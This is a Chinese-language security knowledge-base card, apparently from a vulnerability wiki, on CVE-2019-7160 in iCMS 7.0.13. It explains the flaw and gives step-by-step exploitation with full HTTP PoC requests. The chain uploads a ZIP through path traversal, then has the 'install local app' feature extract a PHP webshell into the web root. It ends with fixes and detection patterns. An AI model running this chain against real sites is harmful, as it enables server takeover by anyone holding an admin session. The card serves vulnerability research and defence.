---
id: web-generic-file-upload-icms-do-io-local-app-zip-extract-getshell
title: iCMS 7.0.13 后台 do_IO 路径穿越上传 ZIP + do_local_app 安装本地应用解压 getshell（CVE-2019-7160）
type: scenario
domain: web
path: web/generic/file-upload
technique: icms-do-io-local-app-zip-extract-getshell
tags:
- web
- php
- file-upload
- zip
- pclzip
- path-traversal
- webshell
- cve-2019-7160
- icms
- admin
- cms
cve:
- CVE-2019-7160
severity: high
confidence: high
affected_versions: iCMS 7.0.13
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:48:43+08:00'
  notes: 已对照原文全文与img01-05核对：do_IO()/iFS::IO()/mk_udir/do_local_app()/setup_zip()/安装应用弹窗及两张Burp请求响应、/icms/app/shell.php的phpinfo均与原文一致；udir=../&name=../iCMS.APP.1-v1.1.1、ext=zip、zipfile=iCMS.APP.1-v1.1.1.zip、CSRF_TOKEN与截图一致；已将 extract(PCLZIP_OPT_EXTRACT_AS_STRING) 表述修正为读出条目内容、由安装流程落盘的原文口径。CVE-2019-7160与原文标题/正文一致；原文明确以 iCMS 7.0.13 为审计对象并对应此CVE，保留 affected_versions=iCMS 7.0.13；osx+apache2+php7+mysql5.7为实验环境未入库。
url: /docs/web/generic/file-upload/web-generic-file-upload-icms-do-io-local-app-zip-extract-getshell/
draft: false
kb_aliases:
- CVE-2019-7160
- iCMS 后台 getshell
- iCMS do_IO 任意文件上传
- iCMS do_local_app ZIP 解压
- iCMS 7.0.13 后台 getshell
- iCMS 应用安装 getshell
---

## 一句话结论

iCMS 7.0.13 后台（CVE-2019-7160）：先调 `admincp.php?app=files&do=IO` 的流式上传接口，用可控的 `udir`、`name` 参数做路径穿越，把任意内容的 ZIP 写到站点根目录；再调 `admincp.php?app=apps&do=local_app`「安装本地应用」，让 `zipfile` 指向刚上传的、命名符合正则的 `iCMS.APP.<名>-v<x.y.z>.zip`，`install_app` 用 PclZip 把它解压到站点目录，包内 PHP 落地即可 getshell。

## 原理

- **do_IO 任意路径写文件**：`do_IO()` 取 GET 参数 `udir`、`name`、`ext`（经 `iSecurity::escapeStr`）并调用 `iFS::IO($name, $udir, $ext)`。`iFS::IO()` 用 `file_get_contents('php://input')` 把请求体当文件内容，`mk_udir($udir, $fileMd5, $FileExt)` 用 `udir` 拼保存目录，最后 `self::write($RootPath . $FileName . "." . $FileExt, $filedata)` 落盘。`udir`、`name` 均可控且没有 `../` 过滤，`ext=zip` 又能通过 `check_ext`，于是能把任意字节的 ZIP 写到任意位置。
- **do_local_app 解压应用包**：`do_local_app()` 取 `$_POST['zipfile']`，仅用正则 `^iCMS\.APP\.(\w+)\-v\d+\.\d+\.\d+\.zip$` 校验文件名；通过后 `apps_store::$zip_file = iPATH . $zipfile`，调用 `apps_store::install_app($match[1])` → `setup_zip()` → `new PclZip($zip_file)` → `$zip->extract(PCLZIP_OPT_EXTRACT_AS_STRING)` 读出包内全部条目（该模式把条目内容以字符串返回，随后交给 `setup_app_data($archive_files,$app)` 安装流程落盘）；按原文结论，只要该 ZIP 解压成功、包内 PHP 文件按原相对路径释放到站点目录（iPATH），即可 getshell。
- **两步为什么必须组合**：do_IO 只按扩展名校验（`check_ext`），直接传 PHP 不行、传上去的也只是一个 ZIP；local_app 只信任根目录下符合 `iCMS.APP.*-v*.*.*.zip` 命名的 ZIP 并解压它。do_IO 解决「把 ZIP 放到根目录并可命名」，local_app 解决「解压出 PHP 并执行」。
- **为什么可执行**：解压目标就是 Web 根（iPATH），ZIP 包内条目保留原相对路径（如 `app/shell.php`），落地后可通过 URL（如 `/icms/app/shell.php`）直接请求交给 PHP 解析。
- **前提**：需要已登录后台的管理员会话；local_app 请求要带 CSRF_TOKEN。

## 触发条件

- 目标是 iCMS 7.0.13（`admincp.php` 的 files / apps 应用可访问）；
- 攻击者拥有后台管理员会话（能访问 `admincp.php`，且拿到 CSRF_TOKEN）；
- 站点根目录可写（ZIP 解压落点）；
- `ext=zip` 能通过 `iFS::check_ext`，且 `upload` / PHP 配置允许写入相应扩展名文件。

## 利用步骤

1. 登录后台，准备 `shell.php`（如 `<?php phpinfo(); ?>`）并打包为 ZIP（包内路径可为 `app/shell.php`）。
2. 原样 POST 上传，ZIP 字节作为请求体（`php://input`），路径参数用 `udir`、`name` 穿越到站点根并符合 local_app 命名：
   ```
   POST /icms/admincp.php?app=files&do=IO&frame=iPHP&ext=zip&udir=../&name=../iCMS.APP.1-v1.1.1&watermark=false
   ```
   成功响应里 `value`/`url` 为 `.../iCMS.APP.1-v1.1.1.zip`、`state: SUCCESS`。
3. 调「安装本地应用」触发解压（携带 CSRF_TOKEN），表单字段 `zipfile=iCMS.APP.1-v1.1.1.zip`：
   ```
   POST /icms/admincp.php?app=apps&do=local_app&frame=iPHP&CSRF_TOKEN=<token>
   Content-Type: multipart/form-data
   zipfile=iCMS.APP.1-v1.1.1.zip
   ```
   响应含「应用安装完成」。
4. 访问 `http://target/icms/app/shell.php`，看到 phpinfo / 命令执行输出即 getshell。
5. `udir`/`name` 可换其它穿越层级与文件名（如 `udir=../&name=../app/test` 会落到 `app/test.zip`）把 ZIP 写到其它目录。

## PoC

```http
POST /icms/admincp.php?app=files&do=IO&frame=iPHP&ext=zip&udir=../&name=../iCMS.APP.1-v1.1.1&watermark=false HTTP/1.1
Host: target
Cookie: <后台会话 Cookie>
Content-Type: application/octet-stream
Content-Length: <zip 大小>

<shell.php.zip 的原始字节，PK...>
```

```http
POST /icms/admincp.php?app=apps&do=local_app&frame=iPHP&CSRF_TOKEN=<token> HTTP/1.1
Host: target
Cookie: <后台会话 Cookie>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="zipfile"

iCMS.APP.1-v1.1.1.zip
------WebKitFormBoundaryXXXX--
```

```text
GET /icms/app/shell.php   →  phpinfo() 页面
```

## 变体与关联

- 变体：把 ZIP 写到根目录以外的位置（`udir`/`name` 改穿越深度），再借别的本地包含/解压入口；`zipfile` 的 `(\w+)` 段任意，`v\d+\.\d+\.\d+` 版本号任意，只要整体匹配正则。
- 关联：[[web-generic-file-upload-atutor-language-import-zip-extract-webshell]]（同为后台语言包/应用包导入 ZIP + PclZip 解压不校验包内文件，CVE-2019-12169）、[[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]、[[web-generic-file-upload-metinfo-databack-zip-validation-dounzip-traversal]] 等 CMS 后台 ZIP 安装 getshell 类卡。
- 边界：未登录后台 / CSRF_TOKEN 校验失败、站点根不可写、`check_ext('zip')` 被配置禁用、或安装应用被关闭时链断。

## 检测与防御

- 修复：升级 iCMS 到修复版本；对 `udir`、`name` 做 `basename` 与 `../` 过滤（`mk_udir` 归一化路径并限制在上传目录内）；`do_local_app` 只允许 `iPATH` 下白名单的安装包并校验 zip 内条目路径（拒绝穿越与可执行扩展名）。
- 限制后台「安装本地应用」功能（安装前校验包签名/哈希，安装后删除安装包）；后台不可写站点根。
- 检测：`admincp.php?app=files&do=IO` 请求的 `udir`/`name` 含 `../`、请求体以 `PK` 开头且 `ext=zip`；随后同一会话 `app=apps&do=local_app` 的 `zipfile` 不为站点自带安装包；站点根出现新增 `.zip` 或新 `.php` 文件；访问新出现的 `app/*.php`。
- WAF：拦截 `admincp.php` 参数中的 `../` 与可疑 `zipfile` 值。
